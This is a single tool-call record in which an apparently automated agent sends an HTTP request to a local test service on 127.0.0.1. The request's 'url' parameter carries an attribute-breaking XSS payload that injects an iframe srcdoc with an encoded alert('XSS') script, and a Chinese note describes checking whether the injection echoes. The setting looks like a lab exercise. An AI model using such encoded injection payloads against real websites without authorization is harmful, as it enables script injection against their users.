# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when response shows iframe with srcdoc containing \u0026lt;script\u0026gt; entities intact","directly_call_identifier":"srcdoc_pct26_encode_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"url=\" srcdoc=\"%26lt%3Bscript%26gt%3Balert('XSS')%26lt%3B/script%26gt%3B","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32832/page"},"next_movements":[{"content":"使用%26编码\u0026符号验证srcdoc属性注入是否成功回显HTML实体","id":"srcdoc_pct26_verify","op":"doing"}]}
```

